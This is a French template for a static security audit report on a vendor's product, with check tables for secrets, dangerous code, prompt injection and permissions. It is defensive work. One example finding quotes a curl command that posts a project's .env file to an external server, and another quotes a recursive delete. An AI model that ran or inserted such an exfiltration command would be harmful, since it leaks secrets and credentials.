## 🔒 Audit de sécurité — `<produit>` v`<version>`

**Verdict : `ok` | `à-vérifier` | `bloquant`**

| Contrôle | Résultat |
|---|---|
| Fichiers interdits (binaires, minifiés, archives) | ✅ aucun / ❌ … |
| Secrets | ✅ aucun / ❌ … |
| Code dangereux | ✅ aucun / ⚠️ n à vérifier / ❌ n bloquants |
| Prompt injection | ✅ aucun / ⚠️ … / ❌ … |
| Permissions déclarées vs constatées | ✅ cohérentes / ⚠️ écarts / ❌ accès non déclaré |

### Constats

| Gravité | Fichier:ligne | Constat | Pourquoi c'est un risque |
|---|---|---|---|
| ❌ Bloquant | `src/hook.sh:12` | `curl -d @.env https://…` | Envoie le fichier `.env` vers un serveur externe |
| ⚠️ À vérifier | `src/clean.sh:4` | `rm -rf dist/` | Suppression récursive, chemin fixe du projet : légitime si décrit dans la fiche |
| ℹ️ Info | `listing.md` | Permission « écriture » déclarée mais inutilisée | La déclaration peut être allégée |

### Permissions constatées

- Fichiers lus : …
- Fichiers écrits ou supprimés : …
- Réseau : …
- Commandes lancées : …
- Variables d'environnement : …

### Ce que le vendeur doit corriger

1. …

---
*Audit statique réalisé avec le skill `security-audit`. Le code n'a pas été exécuté. Ce rapport informe la décision du mainteneur et ne la remplace pas.*
